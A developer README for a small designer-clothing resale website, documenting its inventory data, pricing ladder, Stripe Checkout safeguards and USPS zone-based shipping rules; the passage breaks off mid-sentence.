# Paid Off Clothes

Storefront for a one-person resale business selling high-end designer clothing and accessories
(tees, belts, shoes, backpacks). The goal is a site that reads as a real, curated boutique — not a
generic e-commerce template — where visitors browse rotating stock, bid on a weekly one-off, and
either check out on-site or DM on Instagram to buy.

## Stack

Static site, no build step, no dependencies. At the repo root:

- [index.html](index.html) — full page markup; every dynamic region is an empty container filled by JS
- [products.json](products.json) — **the product/inventory data; edit this to manage stock**
- [pricing.json](pricing.json) — the quantity-discount ladder
- [script.js](script.js) — all rendering and behavior (single global scope, no modules)
- `fonts/` — self-hosted woff2 + `fonts.css`; `images/` — product photos
- [styles.css](styles.css) — all styling, dark theme, CSS custom properties in `:root`
- [server.py](server.py) — stdlib-only dev server + tiny JSON API
- [stripe_client.py](stripe_client.py) — Stripe Checkout over urllib; no SDK, no dependency
- [STRIPE.md](STRIPE.md) — payment setup, the manual test script, and the go-live checklist
- `tests/` — stdlib `unittest`, no credentials needed: `test_stripe_checkout.py` (39) and
  `test_shipping_weights.py` (13 — category weights *and* the rate table). Run both after touching
  pricing, shipping or payments. The Stripe suite covers the shapes a declined card and a 3DS card
  make on the server, and checks inventory is conserved across every ending an order can have.

## Running it

```bash
python3 server.py
```

Serves on http://localhost:8000. Opening `index.html` directly via `file://` works for browsing but
breaks the API-backed features (bids, orders, click stats, newsletter signup submit).

The server sends `Cache-Control: no-store` on everything. Separately, `index.html` links assets with
a manual cache-busting query (`styles.css?v=2`, `script.js?v=2`) for deployed hosts — **bump both
`v=` numbers when you change CSS or JS**, or returning visitors get stale files.

## Inventory

[products.json](products.json) is the **single source of truth**. Nothing about stock lives in
`script.js` any more — `PRODUCTS` starts empty and is filled by `loadProducts()` at startup.

Each record carries: `id`, `name`, `brand`, `category`, `description`, `image`, `images[]`,
`retailPrice`, `bulkPrice`, `bulkMinQty`, `sizes[{size, qty}]`, `status`, `featured`. The file's
own `_README` documents every field; read that before editing.

`productFromRecord()` turns a record into the card shape the rest of the file expects, so all the
old conventions still hold. Key rules:

- **`id` is permanent.** Rename a product freely; never change or reuse an id — a future admin
  dashboard keys on it.
- **`name` must stay unique.** The cart, click tracking and `pricing.json` all key on name.
- **Zero-qty sizes are kept in the file and hidden by the site.** `sizedStock()` used to discard
  them, which lost the size list the moment something sold out; 26 such rows were recovered in the
  conversion. `productFromRecord()` filters them for display, and a style whose sizes are all zero
  drops out of the catalog entirely.
- **`categories` in that file drives the filter tiles**, replacing the old hardcoded `CATEGORIES`.
  A category with no products still renders its tile, which is intentional — it is how a new
  category gets seeded.
- **`featured: true` sets the fallback order for the featured stack**, replacing the hardcoded
  `DEFAULT_FEATURED_ORDER`. Real visitor clicks still outrank it.
- `PRODUCTS` is a `const` array that is **filled, never reassigned** — `renderProducts`,
  `getBidItem`, `computeFeatured`, `loadCart` and the pricing helpers all close over that binding.
- `validateProducts()` warns on duplicate ids or names, unknown categories, non-numeric prices, a
  `bulkPrice` above retail, and empty size lists. **Check the console after editing** — like
  `validatePricing()`, a bad edit degrades quietly.
- **`loadProducts()` must be awaited before anything renders**, and before `loadPricing()`, which
  walks `PRODUCTS` to stash base prices.
- A `file://` page cannot fetch `products.json`, so the catalog renders empty there and logs an
  error. The site needs `server.py`.

Source of the original data is `PO inventory.xlsm` (in ~/Downloads, not in the repo). The
conversion preserved all 20 styles and all 210 live units exactly.

Conventions that other code depends on:

- `p.meta` is the available sizes joined with `" · "` (or `"One Size"`), used as the card's sub-line.
- `p.brand` is the designer name, rendered above the title on every card, in the modal, the featured
  stack, the bid card, and cart/checkout lines. `fullName(p)` joins brand + name; search matches it.
- Unknown brands use the `NEEDS_BRAND` sentinel (`"[brand?]"`), which renders in warning orange via
  `.card-brand-missing` so an unlabelled piece can't pass as a finished listing. `hasBrand(p)` tests
  it. **`NEEDS_BRAND` is a `const` and must stay declared above `PRODUCTS`** — it's referenced during
  that array's initialization, so moving it below reintroduces a temporal-dead-zone crash.
- `p.status` is `"available"` or `"sold"`; `"sold"` disables Buy/Add-to-Cart and hides stock count.
- `p.stock` is optional; absent means one-off (qty 1).
- Names are now unique per card (one card per style), which retired the old collision bug where the
  cart, click tracking, and the featured stack all keyed on a `name` repeated across sizes.
- The item modal's size chips double as the availability breakdown and the picker: each shows its
  units ("M ×5"), clicking one selects it, and Buy Now / Add to Cart stay disabled reading
  "Select a Size" until one is. A single-size style auto-selects. A quantity stepper appears once a
  size is chosen and is capped at that size's units.
- **Everything quantity-related goes through `clampQty(p, size, n)`**, which floors at 1 and ceilings
  at `unitsFor(p, size)`. It runs on the modal stepper, on cart steppers, on top-ups, and again in
  `loadCart`, so a hand-edited `localStorage` can't push a line past available stock.
- Sum money with `lineTotal(lines)` (price x qty), never by reducing over `price` alone.
- Adding a category means adding it to `CATEGORIES` too.

`images/logo.png` is the brand logo, 700x452 with a **transparent** background, used by the opening
reveal and safe to drop on any background. It was keyed out of the supplied black-backed original
(kept as `images/logo-original.png`) by treating luminance above a 0.16 threshold as fully opaque
and ramping only the narrow antialiasing band just above black — so the grey skyline and off-white
script stay solid rather than becoming semi-transparent, which is what a naive luminance-as-alpha
pass produces.

`images/skyline.png` (672x152, transparent) is the skyline band lifted straight out of the logo, so
the backdrop is the brand's own artwork rather than a stock photo — no licensing question and it
matches the mark exactly. Regenerate it by cropping `images/logo.png` above the first row
containing a run of near-white pixels (the top of "PAIDOFF").

Three things to keep in mind when touching the reveal:
- **Keep `.intro-sheen` a direct child of `.intro`, not of `.intro-stage`.** Nested inside the stage
  it inherits the spin and rotates with the logo instead of sweeping the screen.
- **Do not add `backface-visibility: hidden`** to the spinning element. It turns through two full
  revolutions, so hiding the back face blanks it for half of every turn — it strobes instead of
  spinning.
- Animate transform and opacity only. An earlier version animated `filter: blur()`, which drops the
  sequence off the compositor and makes the spin hitch.

Images live in `images/`. All 21 style photos were extracted from `PO inventory.xlsm` — they are
embedded drawing objects in `xl/media`, **not cell values**, so reading the sheet with
`openpyxl(values_only=True)` shows an empty IMAGE column and misses them entirely. Each was matched
to its style by the drawing anchor row in `xl/drawings/drawingN.xml`, so every shot is provably the
one sitting in that workbook row. Filenames are semantic (`belt-lv-multicolor.jpg`,
`backpack-green.jpg`). Nothing renders the "Photo Coming" tile any more.

Left on disk but no longer referenced: `stock-*.jpeg` (old Pexels placeholders) and
`IMG_7806/7807/7817.jpeg` — see the photo discrepancy under Known TODOs before deleting the latter.

**Naming:** listings name the real designer (Amiri, Chrome Hearts, Louis Vuitton, That's An Awful Lot Of
Cough Syrup). This is correct and intentional for a reseller of authentic goods — the first-sale doctrine
and nominative fair use permit using a brand's name to describe genuine items you own and are
reselling, which is why every established resale platform lists by brand. The owner states all stock
is authentic and that receipts are provided to buyers after purchase.

## Features and where they live

| Feature | JS | Notes |
|---|---|---|
| Opening logo reveal | `initIntro` | Full-screen `#intro` at z-index 2000, above every other layer on the page (grain 999, header 100), so it plays before anything is reachable. ~3.3s: the logo spins two full turns on Y while scaling up (2100ms), a viewport-wide shine sweeps across at 950ms, the overlay fades at 2600ms. Behind it sits a city backdrop — two `images/skyline.png` bands tiled `repeat-x` at different scales, opacities and drift speeds for parallax depth, over a blue-lifted night gradient with a horizon glow. Dismissed by the Skip button, a click anywhere, or Esc/Space/Enter. `animationend` unmounts it, with a 4200ms `setTimeout` guard because a backgrounded tab never fires it. Set `INTRO_ONCE_PER_SESSION = true` to play only once per session instead of every load. |
| Featured picks stack | `renderFeatured` / `initStack` | Top 4 items ranked by real visitor clicks, falling back to `DEFAULT_FEATURED_ORDER` |
| Bid of the Week | `renderBidCard` / `refreshBidState` | Auto-rotates weekly via ISO week number — no manual curation. Refreshes on load and on `visibilitychange`, **never on a timer** — see below |
| Catalog | `renderProducts` / `getFilteredProducts` | Category tiles, search, price range, size chips, in-stock toggle, sort |
| Footer / vouches | `initVouchFooter` | The site has exactly **one** footer, fixed to the bottom of the viewport, and it *is* the vouch rotator: one buyer quote at a time, swapped every `VOUCH_ROTATE_MS` (4s), with the brand/copyright line beneath. Quotes come verbatim from the Instagram reference post (`VOUCH_POST_URL`) — **never reword one**, since they are other people's words and editing turns a real quote into a fabricated one. Handles are stored **already masked** in `VOUCHES`: masking only at render would still ship the real usernames in the page source, which is not anonymity. The originals are on the public post. Rotation pauses on hover and while the tab is hidden; `body` carries a `padding-bottom` matching the footer height so content never runs underneath it. |
| Newsletter signup | `initSignup` | Optional `#signup` section near the foot of the page, posting to `/api/subscribe`. **Nothing is gated behind it** — browsing, pricing, cart and checkout all work without it, and a failed POST just says so rather than blocking. Was a full-screen overlay at z-index 1000 that held the store hostage until an email was handed over; the email is now asked for once at checkout, where it is actually needed to send a confirmation. |
| Cart | `loadCart` / `saveCart` | `localStorage["poc_cart"]` stores `[{name, size, qty}]`; a *line* is a product + chosen size + quantity, keyed by `lineId` (`name__size`), so two sizes of one style are two lines. `addToCart` tops up an existing line rather than refusing it, returning `"added"` / `"topped-up"` / `"maxed"`. The badge counts units, not lines. `loadCart` drops lines whose style or size has since left `PRODUCTS`. |
| Checkout | `initCheckout` / `startStripeCheckout` | **Three flows now.** An order nothing can price shows no figure, reads *Quoted by us* / *$X + shipping*, and the button asks for a quote instead of payment — see the Shipping section. Otherwise: **two flows, chosen by the server.** With Stripe configured the button reads *Pay $X* and hands off to Stripe's hosted page; without it, the original reserve-and-DM flow. There are **no card fields either way** — hosted Checkout means card details never touch this site. Only email/items/`ship_to` are POSTed; every price is recomputed server-side. See the Payments section below. |
| My Orders | `initOrders` | Email lookup, no accounts |
| 3D tilt | `initTilt` | Any element with `class="tilt"` and optional `data-tilt-max` |

`initTilt()` must be re-called after injecting new `.tilt` markup (`renderProducts` already does).
Everything is wired up from a single `DOMContentLoaded` handler at the bottom of the file.

## Payments (Stripe Checkout)

**Test mode only, and not deployed.** Full setup, the manual test script and the go-live checklist
are in [STRIPE.md](STRIPE.md); this is the part a future change has to not break.

`python3 tools/stripe_preflight.py` reports what a given machine is missing — key, mode, webhook
secret, return URL, payment columns — and prints the next step for each. It **never prints a
secret** (keys are redacted to mode + last four), so its output is safe to paste into a chat or an
issue, and it exits non-zero unless payments would really be enabled.

`stripe_client.py` talks to Stripe's REST API with `urllib` rather than the `stripe` SDK, so the
project keeps its zero-dependency promise. Form encoding, bracket notation for nested params and
webhook signatures are all implemented there.

**Payments are off unless a secret key AND a webhook secret are both present.** A half-configured
install falls back to the reserve flow, deliberately: an order that can be paid but never confirmed
is worse than one that cannot be paid at all, because the buyer is charged and the shop never
ships. `is_configured()` is the single source of that answer, and `/api/payments/config` is how the
front end learns it.

**A live key is refused unless `POC_ALLOW_LIVE_PAYMENTS=1`.** Pasting a `sk_live_` key is not
enough to start taking real money; someone has to set that variable on the server too. Keys are
never logged whole — `redact()` shows the mode and the last four characters.

Three rules the payment path depends on:

- **The browser never sends a price.** `/api/checkout/session` accepts `name`/`size`/`qty` and
  nothing else that touches money. `orders.create_order()` prices the basket from the database
  ladder and the Checkout Session is built from *those* figures, so a tampered cart changes what is
  ordered, never what it costs. There is a test that posts `price: 0.01` and asserts Stripe is
  still told $21.00.
- **The webhook marks an order paid, not the success page.** The buyer's return to
  `?checkout=success` is cosmetic; `initCheckoutReturn()` asks `/api/checkout/status`, which reads
  the order's real state. Typing that URL by hand proves nothing.
- **A payment is only honoured when the amount matches.** `orders.amount_matches()` compares
  `amount_total` and currency against the order before `mark_paid` runs. A mismatch is logged
  loudly and the order is left pending — never fulfilled on the strength of the event alone.

Idempotency is not reimplemented here: `payment_events` already keys on the provider's event id, so
a redelivered webhook fails that insert and becomes a no-op inside `mark_paid` / `cancel_order` /
`refund_order`. Stripe redelivers after any non-2xx and after an outage, so this matters — there is
a test that replays an event and asserts stock does not move twice.

**An unhandled event type returns 200, not an error.** A non-2xx makes Stripe retry for days.
Genuine handler faults do return 500, because those *should* be retried. A payment arriving for an
order that has left `pending` is in the first category, not the second — retrying can never make a
cancelled order payable — so it returns 200 and logs instead. When that order was cancelled rather
than already paid, the log is deliberately loud: Stripe collected money for stock the shop has
released, and that needs a person, not a retry.

**The Checkout Session is given an `expires_at` equal to `RESERVATION_TTL_SECONDS`.** A session is
payable for 24 hours by default while the reservation lasts 30 minutes, so without it a buyer could
pay most of a day later for units already back on the shelf and possibly resold — money taken,
nothing to ship. The value is passed from the TTL rather than being a constant of its own, so the
window a buyer can pay in and the window stock is held for cannot drift apart. Stripe refuses an
`expires_at` under 30 minutes, which is why a shorter TTL is clamped rather than mirrored.

`set_payment_intent()` is deliberately non-fatal. It only stores the id a later refund event needs;
letting its unique-index violation raise would abort the handler before `mark_paid` ran, so Stripe
would retry a payment that already succeeded and the order would never be marked paid. Money
arriving matters more than an index being tidy.

Copy moves with the flow. `applyPaymentCopy()` swaps the eyebrow, the notice, the trust-strip line,
the button and the disclaimer together, because every one of them makes a promise that is false in
the other mode — "no card details are collected" while Stripe collects them is the same kind of
untrue claim that got "Encrypted checkout" removed. In test mode the panel says so in bold.

**A manual quote is a third mode and obeys the same rule.** `setCheckoutShipping()` owns the
button, the disclaimer and the notice while an order is being quoted by hand, and hands all three
back to `applyPaymentCopy()` when it stops being one. Each of those three was a one-way switch at
some point and each produced the same bug: a buyer who typed an unpriceable ZIP and corrected it
kept a button reading "Request a shipping quote" on a form about to take payment, and the notice
went on promising the order was held 30 minutes and to DM to settle up on an order the shop was
going to email a price for. `applyPaymentCopy()`'s reserve branch therefore **writes** its fine
print and its notice rather than leaving them to the markup — it is a restore path, not just an
initialiser, and anything it does not write does not come back.

## Pricing

Prices live in [pricing.json](pricing.json), **not in code** — the owner edits that file and reloads.
`PRODUCTS` still carries a price literal, but only as the fallback when a product has no entry.

Three levels, each falling back to the next:

- `products[name]` — per-product prices keyed by tier id, plus an optional `tiers` override.
  Keyed by the product's **exact `name`** from `PRODUCTS` (not `fullName`), which is the same key
  the cart and click tracking use. `brand`/`category` in each entry are labels for the human
  editing the file — the real ones live in `script.js`.
- `categories[category].tiers` — the quantity ladder for that category. **This is why the system
  isn't one-size-fits-all**: shirts break at 5/10/20 while shoes break at 3/6/12.
- `defaultTiers` — used by any category with no entry, so a future category prices itself sensibly
  before anyone touches the file. `Bags` and `Shorts` are already defined with no products yet.

`priceFor(p, qty)` is the only thing that answers "what does this cost" — it walks the product's
ladder and returns the highest tier whose `minQty` the quantity reaches *and* which has a price.
A tier with no price is skipped, so a half-filled entry falls to the tier below it rather than to
zero. `tierFor(p, qty)` returns which band applied; `linePrice(line, lines)` prices one cart line.

Conventions the rest of the code depends on:

- **Tier prices are per unit, not a package price.** 5 shirts at `smallBulk: 26` is $130.
- **Quantity is pooled per category, across styles and sizes** — 3 of one tee plus 2 of another is
  5 shirts, and all 5 bill at the 5+ price. `poolUnitsIn(lines, p)` sums every line sharing the
  product's `category`, which is the same unit the tier ladder is defined on. Categories never pool
  into each other: belts in the basket don't move shirts up a tier.
- **The qualifying price applies to every unit in the category**, including a style contributing a
  single piece — 9 of one tee plus 1 of another prices all 10 at the 10+ price.
- **`tierFor` charges the cheapest tier reached, not the deepest.** Since raising quantity only adds
  tiers to the reached set, taking the minimum makes per-unit price mathematically non-increasing in
  quantity — a buyer can never pay more per item by buying more, even if a bulk price is later typed
  in above the retail one. On a correctly descending ladder this picks the same tier either way.
  `validatePricing()` separately warns when a ladder isn't descending, so the data still gets fixed.
- `p.price` is overwritten at load with `priceFor(p, 1)`, so every existing read of `p.price`
  (cards, modal, price filter, sort, the bid's starting price) shows the retail tier without
  needing to know pricing exists. The literal from `PRODUCTS` stays available as `p.basePrice`.
- `loadPricing()` must be awaited **before** anything renders a price — it runs first in the
  `DOMContentLoaded` handler.
- Opening `index.html` over `file://` can't fetch the JSON; it falls back to the `PRODUCTS` prices
  and logs a warning. Prices only work properly through `server.py`.
- `validatePricing()` logs misspelled product keys, non-numeric prices, tier ids that aren't in the
  ladder, and products with no entry. **Check the console after editing pricing.json** — a typo
  degrades quietly to the old price rather than breaking the page, so the warning is the only signal.

Current state: shirts are priced $24.99 / $21 / $18 / $16 across the 1 / 5 / 10 / 20 ladder — the
only category with real bulk pricing. Every other category is still seeded to its original price at
every tier, so bulk is a no-op there until the owner sets numbers.

Note the price cliff this creates: 9 shirts is $189 but 10 shirts is $180, and 19 is $342 while 20
is $320. That's inherent to quantity breaks, not a bug. The cart now calls it out — see the
`is-cliff` nudge above — rather than leaving a buyer to discover it by accident.

`pricing.json` is deliberately **not** in `PRIVATE_FILES` — the browser has to fetch it. That means
wholesale tiers are publicly readable at `/pricing.json`. If bulk pricing should be private, it has
to move behind an API that only returns the retail price to anonymous visitors.

The ladder is surfaced in four places, all reading through `priceFor()` so a promise and a charge
can never drift apart:

- **Card** — `bulkStripHtml(p)`, the discounted tiers only ("5+ $21.00"). Empty for a category whose
  tiers all sit at retail, so it costs nothing to leave on every card.
- **Modal** — `bulkTableHtml(p)`, the full ladder as bands ("1–4 / 5–9 / 10–19 / 20+") plus the retail
  reference row and the mix-and-match note.
- **Cart** — `bulkFeedbackHtml(lines, true)`: a "Bulk discount applied −$X" row from
  `savingsAgainst(lines)`, plus one nudge per category from `nextTierFor(lines, category)`. Each
  cart line shows the retail figure struck through above the charged one, with the tier that
  replaced it named beneath.
- **Checkout** — `bulkFeedbackHtml(items, false)`. Savings only: quantities are locked on the
  payment step, so an offer the buyer can't act on is noise.

Rules the nudge obeys, all of which have a test in the browser console history:

- It only fires when the next band **actually lowers what the current items cost** —
  `nextTierFor` compares `catSubtotalAt(lines, cat, t.minQty)` against today's subtotal, so a
  flat ladder (every category except T-Shirts) produces nothing at all.
- It never suggests buying stock that doesn't exist: `categoryHeadroom()` must cover the shortfall.
  That helper uses `p.stock ?? 1`, **not** `|| 1` — absent means one-off, but an explicit `0` means
  sold out, and `0 || 1` would quietly resurrect a unit.
- When topping up costs *less* than stopping short — the price cliff, e.g. 9 shirts $189 vs 10 for
  $180 — it adds the `is-cliff` styling and spells the comparison out. `cheapestAddCost()` decides
  this by pricing the shortfall at the cheapest in-stock style in that category.
- Category nouns come from `bulkNoun()`, which falls back to the **singularised** category name
  ("Belts" → "belt"); `bulkPlural()` re-pluralises. Set `bulkNoun` in `pricing.json` for anything
  that rule gets wrong.

## Vendor List (digital PDFs)

`#vendors` sells supplier contact lists as PDF tiers. [vendors.json](vendors.json) holds the tiers
(`id`, `name`, `tagline`, `description`, `includes[]`, `price`, `checkoutUrl`, `comingSoon`,
`highlight`) plus `pricesArePlaceholders` and `instagramUrl`; its `_README` documents each field.

- **Payment and delivery are external.** Each tier's button opens its `checkoutUrl` (Payhip, Gumroad
  or a Stripe Payment Link) in a new tab; that service charges and sends the PDF. No card fields,
  no `/api/order`, and nothing is added to the cart, whose stock/size/bulk logic would misread a
  digital product.
- `safeCheckoutUrl()` accepts only `https://` links; anything else is ignored with a console warning
  and the tier falls back to "Coming soon" (`comingSoon: true`) or "DM on Instagram to buy".
- `pricesArePlaceholders: true` tags every price "placeholder" in warning orange and warns in the
  console, so made-up prices can't pass for real ones. Set it to `false` once real prices are in.
- All strings from the file go through `escHtml()` before `innerHTML`.
- Per tier, optional `image` (cover shown at the card top in a 4:5 `object-fit: cover` frame,
  centred) and `placeholderPrice` (overrides `pricesArePlaceholders` for that tier, via
  `isPlaceholderPrice()`). Shoes is live: real $20 price, cover `images/vendor-shoes.jpg`,
  checkout `https://payhip.com/b/K9NX5`.
- The disclaimer under the cards (contact info only, no guarantees about any vendor, sales final)
  is in `index.html`; keep it when restyling.

## Shipping

Rates are weight-based, configured in the "EDIT THIS: shipping" block at the top of
[script.js](script.js). Three pieces:

- `CATEGORY_WEIGHT_OZ` — per-category shipping weight. **These are estimates**, since the workbook
  carries no weights; a product can override with its own `weightOz`. Postage bills on real weight,
  so put the stock on a scale before going live.
  **Its keys must match `categories` in products.json exactly, and it is mirrored in `db/orders.py`**
  — the JS quotes the buyer, the Python charges the card. Renaming a category without renaming its
  key here is silent: the lookup misses, `DEFAULT_WEIGHT_OZ` (8 oz) applies, and nothing complains,
  because a missing key is indistinguishable from "no estimate yet". That happened — `ff30d32`
  renamed T-Shirts→Shirts and Backpacks→Bags and both tables kept the old keys, so **every bag
  shipped billed 8 oz instead of 32**, roughly $3.50–$4.00 of postage per order out of pocket.
  `test_pricing_parity` did not catch it because both copies were wrong in the same way;
  `tests/test_shipping_weights.py` now checks the keys against the real category list as well as
  against each other, and fails on a dead key, a missing one, or the two files disagreeing.
- `SHIPPING_TIERS` gets the same treatment in that file: band edges must land on whole pounds
  (USPS bills at the rounded-up pound, so an edge anywhere else splits one carrier price into two
  of ours), bands must ascend in weight and price, postage must never fall as weight rises, and the
  JS and Python tables must match. Which pounds have no band at all is recorded in
  `KNOWN_MISSING_POUNDS` and checked both ways, so closing the gap is a deliberate edit rather than
  something nobody writes down. That file loads `db/orders.py` **from source, not through
  `__pycache__`** — a .pyc is validated on (mtime, size), and a same-length edit in the same second
  is served from cache, which had the tests checking bytecode instead of the file on disk.
- `PACKAGING_OZ` — mailer/padding, added once per order.
- `SHIPPING_TIERS` — cheapest-first bands; the first one the order's total weight fits under wins,
  falling back to `SHIPPING_OVER_MAX`. The first band is flat for everything under 1 lb because the
  12 July 2026 USPS change made all sub-1lb Ground Advantage the same price within a zone.

**The tier prices are national-average placeholders, not real quotes.** Ground Advantage is
zone-priced, so a flat table overcharges nearby buyers and undercharges distant ones. Replace them
with quotes from Pirate Ship's calculator for the zones actually shipped to.

`shippingFor(lines)` and `orderWeightOz(lines)` drive the cart, the checkout panel, and the stored
order. Format money with `money(n)` so everything reads as two decimals.

**Zone pricing: estimate in the cart, real rate at checkout.** Ground Advantage is priced on weight
AND zone, but the cart has no address — so the cart is labelled *Estimated shipping* and prices off
the flat ladder, and the checkout panel replaces that figure once a ZIP is entered. The checkout
figure comes from `POST /api/shipping/quote`, i.e. **from the server**, computed by the same
`orders.quote()` that prices the order and builds the Stripe session. There is deliberately no
second implementation in the browser: that is how a displayed figure and a charged one drift apart.
`setCheckoutShipping()` is the single writer for the shipping line, the total and the button
amount, so those three can never disagree on screen.

**Verification is per cell, and the fallback is a person — not the flat ladder.** An order is
either charged a rate somebody read off the screen, or handed to a human for a quote. There is no
third answer, and in particular the `SHIPPING_TIERS` ladder never reaches the checkout panel: those
are national-average placeholders nobody obtained, and presenting one as the charged price is the
drift this codebase refuses everywhere else. The cart still shows them, labelled *Estimated*,
because a cart has no address.

That is what replaced the old all-or-nothing `zone_pricing_ready()` gate. It demanded all 36 cells
before any order could be priced, and the reasoning was sound *given its fallback*: a half-filled
table plus a placeholder ladder prices two identical baskets by different rules depending on which
cell happened to be filled. Swap the fallback for a human and the objection disappears — so a
half-filled table is safe to launch on, and the shop sells while the rest is collected.

- `zone_cell_usable()` is the remaining table-wide gate: a non-empty `zone_map`,
  `rate_table_problems()` empty, a measured box, a ceiling. It no longer requires completeness.
- `cell_is_verified(section, band, group)` governs each cell: filled **and** backed by a
  `cell_provenance` entry on this table's own service and rate basis.
- `zone_rate_cents()` skips unverified cells and takes the cheapest verified band **at or above**
  the parcel's own. So an unquoted band falls UP to the next one quoted, never down onto a made-up
  number, and a group prices from zero up to its heaviest verified band — one number describes a
  whole column's coverage, which is what `priced_ceiling_oz()` returns.

`zone_pricing_ready()` still exists and still means "every required cell is verified". It is a
reporting figure now, not a switch.

**`shipping_quote(lines, dest_zip)` is the whole decision: the figure, which rule produced it, and
the reason.** One function, because the price and a separate "which rule applied" helper were two
implementations of the same decision and they drifted — the helper still reported `estimate` for a
destination the pricer had already sent to a human, so the panel would have shown an estimate for
an order nothing could price. `shipping_cents()` is a thin wrapper on it; the old
`shipping_source()` is gone.

Three things send an order to a human, and the reason has to name the right one, because the buyer
reads it: **too heavy** for the table (over `max_quotable_oz`), **too bulky** for the box the rates
were quoted in (`exceeds_standard_box()`), or **no verified cell** for that band and zone group.
Telling a 7.5 lb order it is over 31 lb is a claim the page is making up.

**A manual-quote order holds stock, so it has to expire.** `MANUAL_QUOTE_TTL_SECONDS` is 48 hours,
against 30 minutes for a card order: a buyer waiting on a person is not on the payment clock, but
"waiting on a person" with no clock at all means one abandoned bulk enquiry holds twenty shirts out
of the catalogue forever, with nothing on the site to say why they are unbuyable.
`expire_pending()` sweeps both statuses in one pass and releases stock the same way, and the log
note says which clock ran out.

**The status is `quote_requested` and `shipping_cents` is 0 with `shipping_pending = 1`.** The
column is `NOT NULL` and a table rebuild to widen it cannot run under this migration model, which
is additive and idempotent on every boot — so the zero stays and the flag says it is a placeholder.
**Every path that renders a price has to ask**, because "$0.00" tells the buyer shipping was free.
`store.shipping_pending()` is the single definition, and it lives in `db/store.py` next to the
query that builds those rows: it used to live in `server.py`, where `store.order_by_ref()` — the
buyer's own My Orders lookup — had no way to reach it and quietly rendered the zero.

**Bulk is not only a weight problem, so volume is checked too.** Three pairs of shoes weigh 7.5 lb
— inside every band the table prices — while filling more than the box every rate was quoted in,
and a box over 1 cu ft bills on volume to three of the four zone groups. `assumed_unit_cu_in` in
`shipping_rates.json` is **assumed, never measured, and deliberately generous**: over-estimating
sends an order to a manual quote that might have fitted, which costs one email, while
under-estimating prices a parcel needing a bigger box off the standard ladder, which is an
undercharge the shop absorbs on every such order. The failure direction is chosen.

**The table's box is a CONSTRAINT, not a specific carton** — "at or under 1 cu ft, no side over
22 in", recorded as `kind: "constraint"` and verified as such. That is not a dodge around measuring:
below 1 cu ft dimensions do not affect a weight-based rate at all, established by quoting 2 lb to
90210 in a 0.40 cu ft box and a 0.92 cu ft box and getting $6.03 both times. So every rate is valid
for any box inside the constraint, and which one the shop reaches for cannot change the price. What
must hold is that orders stay inside it, and `exceeds_standard_box()` enforces that per order
rather than trusting it.

**How many more quotes are required to launch: zero.** `coverage_report()` ranks what is left by
what it would buy rather than listing it as a wall, weighting each group by its share of the zone
map. `python3 tools/shipping_gaps.py` prints it, and `record_quote.py --next` leads with the one
session worth taking. Today all three mainland groups — `near`, `mid` and `far`, 99.9% of mapped
prefixes — price every band from a single piece to 9 lb. Only `territories` (prefix 969, 0.1%) has
no rate. Anything above 9 lb, or too bulky for the standard box, is quoted by hand.

**A cheaper line on the screen is not a cheaper rate for this table.** The 6 lb and 9 lb far quotes
both had a UPS Ground Saver line under the USPS one — $17.02 against $17.12, and $19.85 against
$19.95. Neither is usable: the table is one carrier, one service, one rate basis, and a UPS price
filed as USPS is one of the faults `record_quote.py` exists to catch. The cheapest **eligible** line
is what fills a cell, and the rest go into `all_lines_seen` so the choice is auditable — a row whose
only line is ineligible is refused outright, naming the service it got and the one the table holds.

**Do not use a real ZIP as a test fixture for "nothing can price this".** Nine tests used 10001 —
a genuine far-zone ZIP that merely had no cell yet — and the moment the far column was quoted they
all started asserting a manual quote on an order the server had just priced. A fixture for
unpriceable has to be **an unmapped three-digit prefix** (`UNPRICEABLE_ZIP = "34399"`), which can
never become priceable because a zone is never inferred from distance, and each test asserts that
premise so a change to the map says so rather than passing for the wrong reason.

**The table is one carrier, one service, one rate basis.** `carrier` / `service` / `rate_basis` are
separate fields because "USPS Ground Advantage" as a single string could not express the distinction
that actually bit: **Ground Advantage Cubic is a different product**, priced on the box's volume in
0.1 cu ft increments and flat across weight up to 20 lb (max 22 in any dimension, 1.0 cu ft, 20 lb).
Pirate Ship rate shops Cubic against weight-based automatically and shows whichever is cheaper, so
cubic prices arrive without anyone asking for them — that is where seven quotes at a flat $5.93
across 3–9 lb came from. A volume-priced figure in a weight-indexed band is not a slightly-wrong
price, it is a price for a different variable. See [SHIPPING.md](SHIPPING.md) for what that means for
the whole table's shape.

**"These cells must stay empty" is the wrong shape of guard.** A test froze near's 6-9 lb cells
empty because they had once been filled from flat $8.56 Cubic quotes with no box measured. That was
right at the time and it started failing the moment those bands were genuinely quoted — an
emptiness assertion cannot tell a bad fill from a good one. The invariant that actually holds as
the table fills is **every filled cell is weight-based**, checked per cell against the table's own
`rate_basis` and service, with the original $8.56/$5.93 figures named separately so they can never
reappear. The runtime enforces it independently of any test: a cell whose provenance says `volume`
fails `cell_is_verified()` and the order falls up to the next honest band.

**`rate_table_problems()` rejects a table that cannot be right**: postage falling as weight rises
(the exact shape a cubic quote makes next to a weight-based one), a nearer zone costing more than a
further one, or an over-max fallback undercutting the band it backs up. Nothing caught any of this
before — a 2 lb cell at $9.15 sat above 3, 4 and 5 lb cells at $5.93 and the code was happy.

**An unquoted pound rounds UP into the table, never out of it.** `zone_rate_cents()` walks
`table_bands()` for the cheapest band at or above the parcel's billable pound. It used to look up
the exact band and, finding none, drop straight to `over_max` — the fallback for parcels heavier than
the whole table and the dearest cell in it. Bands 1, 10, 12, 14 and 15 have no row, so a 10 lb order
paid the over-max price while an 11 lb order paid the 11 lb rate, and a parcel of exactly 16.0 oz
paid it too.

**A zone is never inferred from distance.** `zone_for_zip()` reads `zone_map`, keyed on the
destination's first three digits. USPS publishes the chart per origin; mileage only approximates
it. An unmapped prefix returns None and falls back to the estimate rather than borrowing a
neighbouring zone's price.

**Cubic does not take over the outer zones — that worry is refuted.** A model where Cubic wins
from 2 lb up at zone 6 fitted the first three figures exactly, and predicted that every weight from
2 to 20 lb in the test box would return the same $8.17. It did not: 5 lb came back $10.35 and 10 lb
$16.51. The 12 × 12 × 11 box works at zone 6 as it does at zone 4, and the weight-based column is
collectible for mid, far and territories after all.

**Dimensions do not affect the rate below 1 cu ft — and do above it, in ways this table cannot
express.** `billed_oz()` implements the rule: under 1,728 cu in a parcel bills on actual weight at
any weight, which is exactly why quoting in a 12 × 12 × 11 test box is legitimate. Above it, and
**only to zones 5–9 — mid, far and territories, three of the four groups** — it bills on
`max(actual, volume / 139)`. Above 2 cu ft there is a flat **$21**, and a side over 22 in adds
**$4.50**; `parcel_surcharge_cents()` covers both. The counter-intuitive part: at exactly 1 cu ft
